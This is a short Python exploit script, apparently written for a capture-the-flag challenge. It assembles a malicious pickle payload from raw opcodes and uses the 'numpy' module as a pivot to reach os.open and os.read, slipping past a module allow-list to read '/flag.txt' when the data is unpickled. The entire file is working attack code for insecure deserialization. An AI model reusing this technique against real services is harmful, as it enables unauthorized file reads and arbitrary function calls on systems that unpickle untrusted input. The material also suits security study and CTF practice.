import pickle


def short_unicode(s: str) -> bytes:
    b = s.encode("utf-8")
    assert len(b) < 256
    return pickle.SHORT_BINUNICODE + bytes([len(b)]) + b


def encode_int(n: int) -> bytes:
    return pickle.BININT + n.to_bytes(4, "little", signed=True)


FLAG_PATH = "/flag.txt"  # adjust once we confirm the real path

out = bytearray()
out += pickle.PROTO + bytes([4])

# push callable: numpy -> os -> read   (module="numpy", qualname="os.read")
out += short_unicode("numpy")
out += short_unicode("os.read")
out += pickle.STACK_GLOBAL

# push callable: numpy -> os -> open   (module="numpy", qualname="os.open")
out += short_unicode("numpy")
out += short_unicode("os.open")
out += pickle.STACK_GLOBAL

# args for open(path, 0)
out += short_unicode(FLAG_PATH)
out += encode_int(0)
out += pickle.TUPLE2
out += pickle.REDUCE  # fd = os.open(path, 0)

# args for read(fd, 4096)
out += encode_int(4096)
out += pickle.TUPLE2
out += pickle.REDUCE  # os.read(fd, 4096)

out += pickle.STOP

with open("payload_pivot.bin", "wb") as f:
    f.write(bytes(out))
